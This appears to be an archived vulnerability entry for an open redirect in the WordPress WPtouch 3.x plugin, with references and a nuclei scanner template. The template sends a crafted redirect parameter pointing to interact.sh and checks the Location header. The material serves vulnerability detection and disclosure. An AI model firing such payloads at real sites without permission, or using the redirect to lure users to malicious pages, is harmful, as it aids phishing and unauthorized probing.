---
title: 'wptouch-open-redirect: WordPress WPtouch 3.x - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WPtouch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wptouch-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/bwmD-pu28OTvM4es7lEfueexWUn9X7R8H8o3mzvdWscGEtVngaTwaD1dQRBKPGkLZFQ7P4u56Uzd6jVNcz9yFffoF5SrWVdA0oBN
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-37-open-redirect
- https://wpscan.com/vulnerability/c07d7717-941c-4952-b4d8-2a54a3eeb95f/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wptouch-open-redirect-3-4-9
- https://cxsecurity.com/issue/WLB-2020030114
- https://vulners.com/packetstorm/PACKETSTORM:170568
- https://patchstack.com/database/wordpress/plugin/wptouch/vulnerability/wordpress-wptouch-plugin-3-6-6-open-redirection
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-1930-open-redirect
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wptouch-wptouch_redirect-parameter-uri-redirection-1-9-32/
---

# wptouch-open-redirect: WordPress WPtouch 3.x - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bwmD-pu28OTvM4es7lEfueexWUn9X7R8H8o3mzvdWscGEtVngaTwaD1dQRBKPGkLZFQ7P4u56Uzd6jVNcz9yFffoF5SrWVdA0oBN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WPtouch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WPtouch plugin 3.x contains an open redirect vulnerability. The plugin fails to properly sanitize user-supplied input. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: wptouch-open-redirect

info:
  name: WordPress WPtouch 3.x - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: |
    WordPress WPtouch plugin 3.x contains an open redirect vulnerability. The plugin fails to properly sanitize user-supplied input. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://cxsecurity.com/issue/WLB-2020030114
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wp-plugin,redirect,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?wptouch_switch=desktop&redirect=https://interact.sh/"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4a0a0047304502204ba2e66a8a4ac23d7f303d20b58aaf58c23fda34dc25277b7e3a4111d7443c77022100ed5f004f24151f6e983c70765afcddf9da600a629261ffef725b5e526f232505:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wptouch-open-redirect-wordpress-wptouch-3-x-open-redirect.yaml`](../../pocs/2025/2025_wptouch-open-redirect-wordpress-wptouch-3-x-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wptouch-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-37-open-redirect
- https://wpscan.com/vulnerability/c07d7717-941c-4952-b4d8-2a54a3eeb95f/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wptouch-open-redirect-3-4-9
- https://cxsecurity.com/issue/WLB-2020030114
- https://vulners.com/packetstorm/PACKETSTORM:170568
- https://patchstack.com/database/wordpress/plugin/wptouch/vulnerability/wordpress-wptouch-plugin-3-6-6-open-redirection
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-1930-open-redirect
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wptouch-wptouch_redirect-parameter-uri-redirection-1-9-32/
